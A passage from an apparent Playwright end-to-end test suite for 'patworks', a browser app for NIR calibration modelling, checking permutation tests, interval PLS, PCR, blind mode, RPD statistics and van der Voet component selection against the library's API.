    [curated.permutation.data.rows, curated.permutation.data.pValue, same(curated.permutation.data.nullStatistics, curatedApi.nulls), Math.abs(curated.permutation.data.observedStatistic - curatedShown.rmsecv) < 1e-9],
    [39, curatedApi.pValue, true, true],
  );
  check("checks: with excluded variables, interval PLS = the API with excludedFeatures", [curated.intervals.data.multi.selectedIntervals, curated.intervals.data.multi.bestScore, curatedApi.excluded > 0], [curatedApi.selected, curatedApi.score, true]);
  // 1434-1526 nm lies inside the excluded range: that interval has no variable left, and says so.
  check(
    "checks: an interval whose variables are all excluded is listed with no score",
    [...(await mc.locator("#ipls-table tbody tr").nth(11).locator("td").allTextContents())].slice(1),
    ["1434–1526 nm", "0", "–", "–", ""],
  );
  check("checks: the code reproduces the exclusions", [/const excluded = \[/.test(await mc.textContent("#perm-code")), /pw\.selectRange/.test(await mc.textContent("#perm-code")), /excludedFeatures/.test(await mc.textContent("#ipls-code"))], [true, true, true]);
  // The code of a check, run in the page's own module, gives its numbers.
  const codeRun = await mc.evaluate(async (code) => {
    const lines = [];
    const log = console.log;
    console.log = (value) => lines.push(value);
    try {
      await new Function(`return (async () => { ${code} })();`)();
    } finally {
      console.log = log;
    }
    return lines[0];
  }, await mc.textContent("#perm-code"));
  check("checks: the permutation code, run, gives the card's numbers", [codeRun.pValue, codeRun.rmsecv], [curated.permutation.data.pValue, curated.permutation.data.observedStatistic]);
  // Review fixes (each of these failed on 1ea1d6e).
  // 2: with "Lowest RMSECV", every shuffle chooses the count again (the API with a gridSearch workflow);
  // the real responses' statistic is the page's RMSECV.
  // (C3 and 1400-1600 nm are still excluded from above: the API call below excludes them too.)
  await mc.selectOption("#lv", "auto");
  await mc.selectOption("#perm-count", "99");
  check("checks: with Lowest RMSECV the shuffles must choose the count again (box on and fixed)", [await mc.isChecked("#perm-rechoose"), await mc.isDisabled("#perm-rechoose")], [true, true]);
  await runCheck(mc, "#perm-run");
  const rechosen = (await checks(mc)).permutation.data;
  const rechooseApi = async (comps) =>
    api(
      mc,
      `const s = globalThis.patworksPage.state();
       const kept = []; let start = -1;
       for (let j = 0; j <= cal.cols; j++) { const keep = j < cal.cols && !s.excludedRanges.some(([a, b]) => cal.axis[j] >= a && cal.axis[j] <= b); if (keep && start < 0) start = j; if (!keep && start >= 0) { kept.push([cal.axis[start], cal.axis[j - 1]]); start = -1; } }
       const sel = s.excludedRanges.length ? [pw.selectRange({ ranges: kept })] : [];
       const lowest = async (d) => { const g = await pw.gridSearch(({ components }) => pw.pipeline(pw.snv(), ...sel, pw.pls({ components, scale: false })), pw.parameterGrid({ components: arg }), d, { method: "venetian", folds: 5, blockSize: 1, refit: false }); return { score: g.bestScore, scoring: g.scoring }; };
       const r = await pw.permutationTest(lowest, cal, { numPermutations: 99, seed: 2300 });
       return { pValue: r.pValue, observed: r.observedStatistic, nulls: Array.from(r.nullStatistics) };`,
      comps,
    );
  const autoApi = await rechooseApi([1, 2, 3, 4, 5, 6, 7, 8, 9, 10]);
  const autoShown = await mc.evaluate(() => globalThis.patworksPage.numbers());
  check(
    "checks: re-choosing permutation test = pw.permutationTest with the lowest-RMSECV gridSearch workflow; its statistic is the page's RMSECV and LV",
    [rechosen.rechoose, rechosen.pValue, same(rechosen.nullStatistics, autoApi.nulls), rechosen.observedStatistic === autoApi.observed, Math.abs(rechosen.observedStatistic - autoShown.rmsecv) < 1e-9, rechosen.observedComponents],
    [true, autoApi.pValue, true, true, true, autoShown.lv],
  );
  check("checks: the re-choosing code makes the same calls", /pw\.permutationTest\(lowestRmsecv, cal, \{ numPermutations: 99, seed: 2300 \}\)/.test(await mc.textContent("#perm-code")), true);
  // A count set by hand: the box is offered (off), and on it gives the same test.
  await mc.selectOption("#lv", "3");
  check("checks: with a count set by hand the box is offered, off", [await mc.isChecked("#perm-rechoose"), await mc.isDisabled("#perm-rechoose")], [false, false]);
  await mc.locator("#perm-rechoose").check();
  await runCheck(mc, "#perm-run");
  const byHand = (await checks(mc)).permutation.data;
  check("checks: by hand with the box on, the shuffles choose again too (= the API)", [byHand.rechoose, byHand.pValue, same(byHand.nullStatistics, autoApi.nulls)], [true, autoApi.pValue, true]);
  check("checks: the text says the model shown uses 3 LV", /the model shown uses 3 LV/.test(await mc.textContent("#perm-text")), true);

  // 1: the preprocessing comparison keeps the excluded variables out; its in-use row is the page's model.
  await mc.selectOption("#lv", "auto");
  await runCheck(mc, "#grid-run");
  const excludedNow = (await mc.evaluate(() => globalThis.patworksPage.state())).excludedRanges.length;
  const pageNow = await mc.evaluate(() => globalThis.patworksPage.numbers());
  const inUse = boardRow(mc, "snv", "pls");
  check(
    "checks: with excluded variables, the comparison's in-use row is the page's LV and RMSECV",
    [excludedNow > 0, ...(await cells(inUse)).slice(1, 5), /pw\.selectRange/.test(await mc.textContent("#grid-code"))],
    [true, "SNV (in use)", "PLS", `${pageNow.lv} LV`, pageNow.rmsecv.toFixed(4), true],
  );
  const mscRow = boardRow(mc, "msc", "pls");
  const promised = (await cells(mscRow)).slice(3, 5);
  await mscRow.locator("button").tap();
  await mc.locator("#grid-use").tap();
  const applied = await mc.evaluate(() => globalThis.patworksPage.numbers());
  check("checks: Use candidate with excluded variables gives the LV and RMSECV the table promised", [`${applied.lv} LV`, applied.rmsecv.toFixed(4)], promised);

  // With PCR on the page (and a scaled chain), the checks use PCR and say so;
  // interval PLS stays PLS and the card says the line is the page's PCR.
  // A fresh browser: the one above keeps its curation (C3 and variables excluded).
  const pcContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
  const pc = await pcContext.newPage();
  pc.on("pageerror", (error) => errors.push(`checks PCR: ${error.message}`));
  await ready(pc, `${origin}/?lv=4&model=pcr&pre=${encodeURIComponent("snv>autoscale")}`);
  await pc.locator("#checks-panel > summary").tap();
  await pc.waitForFunction(() => Boolean(globalThis.patworksModelChecks), null, { timeout: 20000 });
  await pc.selectOption("#perm-count", "99");
  await runCheck(pc, "#perm-run");
  const pcrPerm = (await checks(pc)).permutation.data;
  const pcrPermApi = await api(
    pc,
    `const t = await pw.permutationTest(pw.pipeline(pw.snv(), pw.standardScale(), pw.pcr({ components: 4, scale: false, fitIntercept: true })), cal, { cv: { method: "venetian", folds: 5, blockSize: 1 }, numPermutations: 99, seed: 2300 });
     return [t.pValue, Array.from(t.nullStatistics)];`,
  );
  check(
    "checks PCR: the permutation test fits the page's PCR (= pw.permutationTest with pw.pcr), its code says pw.pcr, the text says PCs",
    [pcrPerm.pValue, same(Array.from(pcrPerm.nullStatistics), pcrPermApi[1]), /pw\.pcr\(\{ components: 4, scale: false, fitIntercept: true \}\)/.test(await pc.textContent("#perm-code")), /with 4 PC\b/.test(await pc.textContent("#perm-text"))],
    [pcrPermApi[0], true, true, true],
  );
  await pc.selectOption("#ipls-count", "5");
  await pc.selectOption("#ipls-mode", "single");
  await runCheck(pc, "#ipls-run");
  check("checks PCR: interval PLS says it is PLS by definition, compared with the page's PCR", /interval PLS is PLS by definition/.test(await pc.textContent("#ipls-text")), true);
  await runCheck(pc, "#grid-run");
  check(
    "checks PCR: the comparison has both models; the PCR row with the page's count by hand is not in use unless its count is the page's",
    [/\["PCR", pw\.pcr\(\{ components: 10/.test(await pc.textContent("#grid-code")), (await board(pc)).filter((r) => r.model === "pcr").length, await pc.locator("#grid-table td", { hasText: "(in use)" }).count()],
    [true, 10, 0],
  );
  await pcContext.close();
  await mcContext.close();

  // 3: a worker that cannot load gives an error every time, and never hangs.
  const brokenContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
  await brokenContext.route("**/model-checks-worker.js", (route) => route.fulfill({ status: 404, body: "" }));
  const bk = await brokenContext.newPage();
  await ready(bk, `${origin}/?lv=4`);
  await bk.locator("#checks-panel > summary").tap();
  await bk.waitForFunction(() => globalThis.patworksModelChecks);
  const brokenRuns = [];
  for (const button of ["#perm-run", "#ipls-run"]) {
    await bk.locator(button).tap();
    await bk.waitForFunction(() => !globalThis.patworksModelChecks.running(), null, { timeout: 15000 }).catch(() => {});
    brokenRuns.push([await bk.evaluate(() => globalThis.patworksModelChecks.running()), /^The check failed/.test(await bk.textContent(button === "#perm-run" ? "#perm-status" : "#ipls-status"))]);
  }
  check("checks: with the worker missing, two runs give two errors and nothing hangs", brokenRuns, [[null, true], [null, true]]);
  await brokenContext.close();

  // 4: a window button names the window the page will set (at least 10 variables) and is off for the window in use.
  const nw = await (await browser.newContext({ ...devices["iPad (gen 7) landscape"] })).newPage();
  nw.on("pageerror", (error) => errors.push(`checks narrow: ${error.message}`));
  await ready(nw, `${origin}/?lv=auto&from=1100&to=1118&pre=none`);
  await nw.locator("#checks-panel > summary").tap();
  await nw.waitForFunction(() => globalThis.patworksModelChecks);
  await nw.selectOption("#ipls-count", "20");
  await nw.selectOption("#ipls-mode", "forward");
  await runCheck(nw, "#ipls-run");
  const narrow = (await checks(nw)).intervals.data;
  const buttons = await nw.locator("#ipls-actions button").evaluateAll((list) => list.map((b) => [b.id, b.textContent, b.disabled]));
  const hull = buttons.find(([id]) => id === "ipls-use-hull");
  const bestButton = buttons.find(([id]) => id === "ipls-use-best");
  const single = narrow.windows[narrow.bestInterval].span;
  const labelled = /\((\d+)–(\d+) nm\)/.exec(bestButton?.[1] ?? "");
  check(
    "checks: one-variable intervals: the hull is the window in use (disabled); the best interval's button names the widened window",
    [hull?.[1], hull?.[2], single[0] === single[1], Number(labelled?.[2]) - Number(labelled?.[1]), bestButton?.[2]],
    ["Use the hull (1100–1118 nm): in use", true, true, 18, false],
  );
  await nw.locator("#ipls-use-best").tap();
  check("checks: that button sets exactly the window it names", await nw.evaluate(() => [globalThis.patworksPage.state().from, globalThis.patworksPage.state().to]), [Number(labelled[1]), Number(labelled[2])]);

  // 9: opening another study ends a running check.
  await nw.selectOption("#perm-count", "999");
  await nw.locator("#perm-run").tap();
  await nw.waitForFunction(() => globalThis.patworksModelChecks.running() === "permutation");
  await nw.setInputFiles("#spectra-open", fixtures.jcamp.map(({ name, buffer }) => ({ name, mimeType: "application/octet-stream", buffer })));
  await nw.waitForFunction(() => /^Opened/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  await idle(nw);
  check(
    "checks: opening another study stops a running check and says why",
    [await nw.evaluate(() => globalThis.patworksModelChecks.running()), /^Stopped after .* \(another study was opened\)/.test(await nw.textContent("#perm-status"))],
    [null, true],
  );
  await nw.context().close();

  // 7: a study with groups of equal size: from 7 groups on, whole groups are shuffled (pw.permutationTest's
  // groups: true); with fewer (k groups have only k! orders) rows are shuffled one by one, and the card says
  // why. The library's advice is put in the page's terms.
  const beerJson = JSON.parse(readFileSync(join(web, "data/beer.json"), "utf8"));
  for (const [count, size] of [[8, 5], [2, 20]]) {
    const lines = [["id", "role", "batch", "extract (% Plato)", ...beerJson.axis].join(",")];
    beerJson.calibration.X.forEach((x, i) => lines.push([`C${i + 1}`, "calibration", `B${Math.floor(i / size)}`, beerJson.calibration.y[i], ...x].join(",")));
    beerJson.test.X.forEach((x, i) => lines.push([`T${i + 1}`, "test", `B${count + Math.floor(i / size)}`, beerJson.test.y[i], ...x].join(",")));
    const gp = await (await browser.newContext({ ...devices["iPad (gen 7) landscape"] })).newPage();
    gp.on("pageerror", (error) => errors.push(`checks groups: ${error.message}`));
    await ready(gp, `${origin}/?lv=4`);
    await gp.setInputFiles("#spectra-open", { name: "beer-batches.csv", mimeType: "text/csv", buffer: Buffer.from(lines.join("\n")) });
    await gp.waitForFunction(() => /^Opened beer-batches/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
    await idle(gp);
    await byRow(gp);
    await gp.selectOption("#lv", "4");
    await gp.locator("#checks-panel > summary").tap();
    await gp.waitForFunction(() => globalThis.patworksModelChecks);
    await gp.selectOption("#perm-count", "99");
    await runCheck(gp, "#perm-run");
    const grouped = (await checks(gp)).permutation.data;
    const groupedApi = await gp.evaluate(
      async ([size, whole]) => {
        const pw = await import(new URL("patworks.js", location.href).href);
        await pw.load();
        const cal = (await pw.datasets.load("beer")).role("calibration");
        const data = new pw.Dataset({ ...cal, groups: cal.ids.map((_, i) => `B${Math.floor(i / size)}`), groupName: "batch" });
        const r = await pw.permutationTest(pw.pipeline(pw.snv(), pw.pls({ components: 4, scale: false })), data, { cv: { method: "venetian", folds: 5, blockSize: 1 }, numPermutations: 99, seed: 2300, ...(whole ? { groups: true } : {}) });
        return { pValue: r.pValue, nulls: Array.from(r.nullStatistics), units: r.numPermutationUnits };
      },
      [size, count >= 7],
    );
    const text = await gp.textContent("#perm-text");
    if (count >= 7) {
      check(
        "checks groups: 8 batches of 5 are shuffled whole (= pw.permutationTest with groups: true), and said so in the page's terms",
        [grouped.groups, grouped.pValue, same(grouped.nullStatistics, groupedApi.nulls), groupedApi.units, /whole groups \(batch: 8 groups of equal size\) are shuffled/.test(text), /does not keep batches whole/.test(text), /method: "groups"/.test(text)],
        [true, groupedApi.pValue, true, 8, true, true, false],
      );
    } else {
      check(
        "checks groups: 2 batches of 20 (2 orders only) are not shuffled whole: rows one by one (= the API without groups), the reason and the caveat said",
        [grouped.groups, grouped.pValue, same(grouped.nullStatistics, groupedApi.nulls), /only 2 groups \(batch\): 2 groups have 2 orders, so a test that keeps them together cannot give p below about 1\/2/.test(text), /replicates within a group make this p optimistic/.test(text), /does not clearly beat chance/.test(text)],
        [false, groupedApi.pValue, true, true, true, false],
      );
    }
    await gp.context().close();
  }

  // N1: a fit that fails (too few variables left) does not leave the card waiting: Use this window stays
  // available, and it recovers.
  {
    const fp = await (await browser.newContext({ ...devices["iPad (gen 7) landscape"] })).newPage();
    fp.on("pageerror", (error) => errors.push(`checks failed fit: ${error.message}`));
    await ready(fp, `${origin}/?lv=4&from=1100&to=2250`);
    await fp.locator("#checks-panel > summary").tap();
    await fp.waitForFunction(() => globalThis.patworksModelChecks);
    await fp.locator("#curation-form-panel summary").tap();
    await fp.fill("#range-from", "1110");
    await fp.fill("#range-to", "1300");
    await fp.locator("#exclude-range-button").tap();
    await runCheck(fp, "#ipls-run");
    await runCheck(fp, "#grid-run");
    await boardRow(fp, "msc", "pls").locator("button").tap();
    const offered = await fp.textContent("#ipls-use");
    await fp.fill("#window-to", "1300");
    await fp.locator("#window-to").press("Tab");
    check(
      "checks: after a fit that fails, nothing waits for it: no refit note, Use this window and Use candidate stay available",
      [await fp.isVisible("#error"), await fp.textContent("#check-ipls-stale"), await fp.isEnabled("#ipls-use"), await fp.isEnabled("#grid-use")],
      [true, "", true, true],
    );
    await fp.locator("#ipls-use").tap();
    const [, from, to] = /\((\d+)–(\d+) nm\)/.exec(offered);
    check(
      "checks: Use this window then recovers the page",
      [await fp.isVisible("#error"), await fp.evaluate(() => [globalThis.patworksPage.state().from, globalThis.patworksPage.state().to]), (await checks(fp)).intervals.stale],
      [false, [Number(from), Number(to)], true],
    );
    await fp.context().close();
  }

  // Blind mode: the checks run, receive calibration rows only, log nothing and show no test number.
  const blindContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
  const bl = await blindContext.newPage();
  bl.on("pageerror", (error) => errors.push(`checks blind: ${error.message}`));
  await ready(bl, `${origin}/?blind=1&lv=4`);
  await bl.locator("#checks-panel > summary").tap();
  await bl.waitForFunction(() => globalThis.patworksModelChecks);
  const exposuresBefore = (await bl.evaluate(() => globalThis.patworksPage.state())).exposures.length;
  await runCheck(bl, "#perm-run");
  await runCheck(bl, "#ipls-run");
  await runCheck(bl, "#grid-run");
  const sent = await bl.evaluate(() => globalThis.patworksModelChecks.lastSent());
  const blindResults = await checks(bl);
  const cardText = await bl.textContent("#checks-card");
  check(
    "checks blind: all three run; the worker gets the 40 calibration rows only; no exposure is logged; RMSEP stays hidden",
    [
      Boolean(blindResults.permutation && blindResults.intervals && blindResults.grid),
      sent.ids.length,
      sent.roles.every((role) => role === "calibration"),
      sent.ids.every((id) => id.startsWith("C")),
      (await bl.evaluate(() => globalThis.patworksPage.state())).exposures.length - exposuresBefore,
      await bl.textContent("#tile-rmsep"),
    ],
    [true, 40, true, true, 0, "hidden"],
  );
  check("checks blind: the card shows no test number (A2's RMSEP 0.792 appears nowhere; no RMSEP or test beer)", [/0\.792|RMSEP|T\d+\b/.test(cardText)], [false]);
  // RPDP and SEP come from the test references: hidden with RMSEP, in the tiles and in every file.
  check(
    "checks blind: RPDP and SEP are hidden in the tiles; RPDC and RPDCV (calibration only) are shown",
    [await bl.textContent("#tile-rpdp"), await bl.textContent("#tile-sep"), /^RPDC [\d.]+ \(SD\/RMSE\)$/.test(await bl.textContent("#tile-rpdc")), /^RPDCV [\d.]+ \(SD\/RMSE\)$/.test(await bl.textContent("#tile-rpdcv"))],
    ["RPDP hidden", "", true, true],
  );
  await bl.locator("#export-panel summary").tap();
  const [blindStats] = await Promise.all([bl.waitForEvent("download"), bl.locator('button[data-export="statistics"]').tap()]);
  const blindCsv = readFileSync(await blindStats.path(), "utf8");
  check("checks blind: the Model statistics file has no test row", [blindCsv.trim().split("\n").map((l) => l.split(",")[0]), /RPDP/.test(blindCsv)], [["set", "calibration", "cross-validation"], false]);
  await bl.locator("#grid-table tbody tr button").first().tap();
  await bl.locator("#grid-use").tap();
  check("checks blind: Use candidate works while blind, and RMSEP and RPDP stay hidden", [await bl.textContent("#tile-rmsep"), await bl.textContent("#tile-rpdp"), (await bl.evaluate(() => globalThis.patworksPage.state())).exposures.length - exposuresBefore], ["hidden", "RPDP hidden", 0]);
  check("checks blind: the permutation result is the same as when not blind", blindResults.permutation.data.pValue, 0.005);
  await blindContext.close();

  // RPD and SEP in the tiles and files; the van der Voet rule on the page, by batches, in a saved analysis and the address.
  const rpContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
  const rp = await rpContext.newPage();
  rp.on("pageerror", (error) => errors.push(`rpd: ${error.message}`));
  await ready(rp, `${origin}/?lv=4`);
  const evaluated = await api(
    rp,
    `const f = await pw.pipeline(pw.snv(), pw.pls({ components: 4, scale: false })).fit(cal);
     const cv = await pw.crossValidate(pw.pipeline(pw.snv(), pw.pls({ components: 4, scale: false })), cal, { method: "venetian", folds: 5 });
     const test = data.role("test");
     const pick = (e) => [e.rmse, e.bias, e.sep, e.r2, e.referenceSD, e.rpd];
     const out = [pick(await pw.evaluate(cal, await f.predict(cal))), pick(await pw.evaluate(cal, cv.predictions)), pick(await pw.evaluate(test, await f.predict(test)))];
     f.dispose();
     return out;`,
  );
  const st = (await rp.evaluate(() => globalThis.patworksPage.numbers())).statistics;
  check(
    "rpd: RMSE, bias, SEP, R2, reference SD and RPD of calibration, cross-validation and test = pw.evaluate (1e-12)",
    ["calibration", "crossValidation", "test"].every((set, k) => ["rmse", "bias", "sep", "r2", "referenceSD", "rpd"].every((key, j) => Math.abs(st[set][key] - evaluated[k][j]) <= 1e-12 * Math.max(1, Math.abs(evaluated[k][j])))),
    true,
  );
  check(
    "rpd: the tiles show RPDC, RPDCV and RPDP (SD/RMSE) and the test SEP",
    [await rp.textContent("#tile-rpdc"), await rp.textContent("#tile-rpdcv"), await rp.textContent("#tile-rpdp"), await rp.textContent("#tile-sep")],
    [`RPDC ${evaluated[0][5].toFixed(2)} (SD/RMSE)`, `RPDCV ${evaluated[1][5].toFixed(2)} (SD/RMSE)`, `RPDP ${evaluated[2][5].toFixed(2)} (SD/RMSE)`, `SEP ${evaluated[2][2].toFixed(3)} % Plato`],
  );
  await rp.locator("#export-panel summary").tap();
  const [statsFile] = await Promise.all([rp.waitForEvent("download"), rp.locator('button[data-export="statistics"]').tap()]);
  const statsLines = readFileSync(await statsFile.path(), "utf8").trim().split("\n").map((l) => l.split(","));
  check(
    "rpd: the Model statistics file: three rows at full precision, RPD named",
    [statsLines[0].join(), statsLines.slice(1).map((l) => [l[0], l[1], l[7]].join(" ")), Number(statsLines[3][8]) === st.test.rpd, Number(statsLines[3][5]) === st.test.sep],
    ["set,n,reference_sd_pct_plato,rmse_pct_plato,bias_pct_plato,sep_pct_plato,r2,rpd_name,rpd_sd_over_rmse", ["calibration 40 RPDC", "cross-validation 40 RPDCV", "test 20 RPDP"], true, true],
  );
  await rp.selectOption("#lv", "vandervoet");
  await rp.selectOption("#pre-scatter", "none");
  const byRule = await rp.evaluate(() => globalThis.patworksPage.numbers());
  check(
    "van der Voet: the page's choice for raw spectra: 3 LV (p 0.0145, 0.0005, 0.412 against 9 LV)",
    [byRule.lv, byRule.vanDerVoet.best + 1, byRule.vanDerVoet.pValues, await rp.locator('#lv option[value="vandervoet"]').textContent()],
    [3, 9, [0.0145, 0.0005, 0.412], "van der Voet rule (3)"],
  );
  const [voetSaved] = await Promise.all([rp.waitForEvent("download"), rp.locator("#analysis-save").tap()]);
  const voetFile = JSON.parse(readFileSync(await voetSaved.path(), "utf8"));
  check("van der Voet: a saved analysis keeps the rule, and says it needs a page that knows it", [voetFile.version, voetFile.requires, voetFile.settings.lv, voetFile.results.statistics.test.rpd === byRule.statistics.test.rpd], [4, ["van-der-voet"], "vandervoet", true]);
  await ready(rp, `${origin}/?lv=vandervoet&pre=none`);
  check("van der Voet: a link can name the rule", [await rp.inputValue("#lv"), await rp.textContent("#tile-lv")], ["vandervoet", "3"]);
  await rp.selectOption("#lv", "4");
  await rp.setInputFiles("#analysis-open", { name: "voet.json", mimeType: "application/json", buffer: Buffer.from(JSON.stringify(voetFile)) });
  await rp.waitForFunction(() => /voet\.json/.test(document.getElementById("file-status").textContent));
  await idle(rp);
  check("van der Voet: opening it restores the rule and its count", [await rp.inputValue("#lv"), await rp.textContent("#tile-lv")], ["vandervoet", "3"]);
  // Beer as a CSV with batches of two rows: the page's rule and the comparison flip whole batches.
  const batches = await rp.evaluate(async () => {
    const pw = await import(new URL("patworks.js", location.href).href);
    await pw.load();
    const d = await pw.datasets.load("beer");
    const lines = [["id", "role", "batch", "y", ...d.axis].join(",")];
    d.ids.forEach((id, i) => lines.push([id, d.roles[i], `b${i >> 1}`, d.y[i], ...d.X.subarray(i * d.cols, (i + 1) * d.cols)].join(",")));
    return lines.join("\n");
  });
  await rp.setInputFiles("#spectra-open", { name: "batches.csv", mimeType: "text/csv", buffer: Buffer.from(batches) });
  await rp.waitForFunction(() => /^batches/.test(document.getElementById("lede").textContent));
  await idle(rp);
  check(
    "van der Voet: opening another file keeps the rule, and the new study is fitted by it",
    await rp.evaluate(() => [document.getElementById("lv").value, globalThis.patworksPage.state().lv, globalThis.patworksPage.numbers().vanDerVoet?.units, document.getElementById("error").hidden]),
    ["vandervoet", "vandervoet", 20, true],
  );
  await byRow(rp);
  await rp.selectOption("#pre-scatter", "none");
  await rp.selectOption("#lv", "vandervoet");
  const batchRule = await rp.evaluate(() => globalThis.patworksPage.numbers());
  check(
    "van der Voet by batch: 20 independent units, 1 LV (p 0.061), as the reference; the tile says by group",
    [batchRule.vanDerVoet?.grouped, batchRule.vanDerVoet?.units, batchRule.vanDerVoet?.pValues, batchRule.lv, /^van der Voet rule by group/.test(await rp.textContent("#tile-lv-note"))],
    [true, 20, [0.061], 1, true],
  );
  await rp.locator("#checks-panel > summary").tap();
  await rp.waitForFunction(() => globalThis.patworksModelChecks);
  await rp.selectOption("#grid-rule", "vandervoet");
  await runCheck(rp, "#grid-run");
  check(
    "van der Voet by batch: the comparison's row is the page's model, and its text says so",
    [await rp.locator("#grid-table td", { hasText: "(in use)" }).allTextContents(), /the rows of a group keep one sign, 20 groups/.test(await rp.textContent("#grid-text"))],
    [["No preprocessing (in use)"], true],
  );
  await rpContext.close();

  // Review fixes (these failed on 70889d0, except that a linked chain keeps the rule).
  // The rule needs the engine's extras module: when that cannot load, a page that starts with the rule still starts.
  for (const [query, wanted, said = /^The van der Voet rule could not be used; the page starts with the lowest RMSECV\./] of [
    ["lv=vandervoet", ["snv", "pls", "auto", 7]],
    ["lv=vandervoet&pre=none&model=pcr", ["none", "pcr", "auto", 6]],
    // A chain that cannot be fitted either: both are left out, and both are said.
    [`lv=vandervoet&pre=${encodeURIComponent("peak(300)")}`, ["snv", "pls", "auto", 7], /^The linked preprocessing was not fitted; .*300 nm, lies outside .*The van der Voet rule could not be used/],
  ]) {
    const noExtras = await browser.newContext({ ...devices["iPad (gen 7) landscape"], serviceWorkers: "block" });
    await noExtras.route("**/patworks_extra*", (route) => route.abort());
    const nx = await noExtras.newPage();
    nx.on("pageerror", (error) => errors.push(`no extras: ${error.message}`));
    await nx.goto(`${origin}/?${query}`);
    await nx.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–", null, { timeout: 30000 }).catch(() => {});
    await idle(nx);
    check(
      `van der Voet: ?${query} without the extras module starts with the lowest RMSECV, keeps what can be fitted and says so`,
      await nx.evaluate((words) => {
        const s = globalThis.patworksPage?.state();
        return [s?.preprocess, s?.model, s?.lv, Number(document.getElementById("tile-lv").textContent), document.getElementById("lv").value, new RegExp(words).test(document.getElementById("error").textContent)];
      }, said.source),
      [...wanted, "auto", true],
    );
    await noExtras.close();
  }
  {
    // The same fallback when a file is opened: the module cannot load, and the rule is chosen all the same.
    const goneContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"], serviceWorkers: "block" });
    const gx = await goneContext.newPage();
    gx.on("pageerror", (error) => errors.push(`extras gone: ${error.message}`));
    await goneContext.route("**/patworks_extra*", (route) => route.abort());
    await ready(gx, `${origin}/`);
    await gx.selectOption("#lv", "vandervoet");
    await idle(gx);
    const before = await gx.evaluate(() => [globalThis.patworksPage.state().lv, /could not be fitted/.test(document.getElementById("error").textContent)]);
    await gx.setInputFiles("#spectra-open", { name: "batches.csv", mimeType: "text/csv", buffer: Buffer.from(batches) });
    await gx.waitForFunction(() => /^Opened batches\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
    await idle(gx);
    check(
      "van der Voet: a file opened while the extras module cannot load is shown with the lowest RMSECV, and the page says so",
      [before, await gx.evaluate(() => [globalThis.patworksPage.state().lv, document.getElementById("lv").value, document.getElementById("tile-rmsecv").textContent !== "–", /^The van der Voet rule could not be used; batches\.csv is shown with the lowest RMSECV\./.test(document.getElementById("error").textContent)])],
      [["vandervoet", true], ["auto", "auto", true, true]],
    );
    await goneContext.close();
  }
  {
    const fixContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"], acceptDownloads: true });
    const fx = await fixContext.newPage();
    fx.on("pageerror", (error) => errors.push(`compare fixes: ${error.message}`));
    // Beer with SNV: both rules choose 7 LV, but the shuffles choose by another rule, so the permutation test is stale.
    await ready(fx, `${origin}/?lv=vandervoet&pre=${encodeURIComponent("peak(300)")}`);
    check(
      "van der Voet: a linked chain that cannot be fitted does not take the rule with it",
      [await fx.evaluate(() => [globalThis.patworksPage.state().preprocess, globalThis.patworksPage.state().lv]), /^The linked preprocessing was not fitted/.test(await fx.textContent("#error"))],
      [["snv", "vandervoet"], true],
    );
    await ready(fx, `${origin}/?lv=auto`);
    await fx.locator("#checks-panel > summary").tap();
    await fx.waitForFunction(() => globalThis.patworksModelChecks);
    await fx.selectOption("#perm-count", "99");
    await runCheck(fx, "#perm-run");
    await fx.selectOption("#ipls-count", "10");
    await runCheck(fx, "#ipls-run");
    const permBefore = [await fx.textContent("#tile-lv"), (await checks(fx)).permutation.stale];
    await fx.selectOption("#lv", "vandervoet");
    await idle(fx);
    const byVoet = [await fx.textContent("#tile-lv"), (await checks(fx)).permutation.stale, (await checks(fx)).intervals.stale, /count chosen by the lowest RMSECV; it is now chosen by the van der Voet rule/.test(await fx.textContent("#check-perm-stale"))];
    await fx.selectOption("#lv", "7");
    await idle(fx);
    const byHand = (await checks(fx)).permutation.stale;
    await fx.selectOption("#lv", "auto");
    await idle(fx);
    check(
      "checks: a permutation test is stale when the rule for the count changes, also at the same count, and current again when it is back; interval PLS stays current",
      [permBefore, byVoet, byHand, (await checks(fx)).permutation.stale, await fx.isVisible("#check-perm-stale")],
      [["7", false], ["7", true, false, true], true, false, false],
    );
    // Spectra of four sources of variance (PCR stops at the rank of the folds) with a unit that a spreadsheet would run.
    const source = (i, k) => Math.sin(1.7 * i * k + k) + 0.3 * Math.cos(0.9 * i + 2 * k);
    const rankCsv = [
      ["id", "conc (=1+1)", ...Array.from({ length: 30 }, (_, j) => 1000 + 10 * j)].join(","),
      ...Array.from({ length: 24 }, (_, i) =>
        [`R${i + 1}`, 10 + source(i, 1) + 0.5 * source(i, 2) + 0.2 * Math.sin(5.3 * i), ...Array.from({ length: 30 }, (_, j) => 1 + [1, 2, 3, 4].reduce((sum, k) => sum + source(i, k) * Math.exp(-(((j - 6 * k) / 4) ** 2)), 0))].join(","),
      ),
    ].join("\n");
    await fx.setInputFiles("#spectra-open", { name: "rank.csv", mimeType: "text/csv", buffer: Buffer.from(rankCsv) });
    await fx.waitForFunction(() => /^Opened rank\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
    await idle(fx);
    await runCheck(fx, "#grid-run");
    const rankBoard = await board(fx);
    const rankCode = await fx.evaluate(async (text) => {
      const table = console.table;
      let shown = null;
      console.table = (rows) => (shown = rows);
      try {
        await new (Object.getPrototypeOf(async function () {}).constructor)("files", document.getElementById("grid-code").textContent)({ "rank.csv": text });
      } finally {
        console.table = table;
      }
      return shown.filter((r) => r.rule !== "van der Voet").map((r) => [r.recipe, r.model, r.components ?? null, r.rmsecv ?? null]);
    }, rankCsv);
    const rankLabels = await fx.evaluate(() => [...document.querySelectorAll("#grid-table tbody tr")].map((tr) => tr.cells[1].textContent.replace(" (in use)", "")));
    const rawPcr = (await checks(fx)).grid.data.candidates[10];
    const plainRows = (rows) => rows.map((r) => JSON.stringify(r)).sort();
    check(
      "compare: PCR at the rank of the folds: the code shown gives the table, not a failed row",
      [rawPcr.status, rawPcr.maxComponents, same(plainRows(rankCode), plainRows(rankBoard.map((r, k) => [rankLabels[k], r.model.toUpperCase(), r.components ?? null, r.rmsecv ?? null])))],
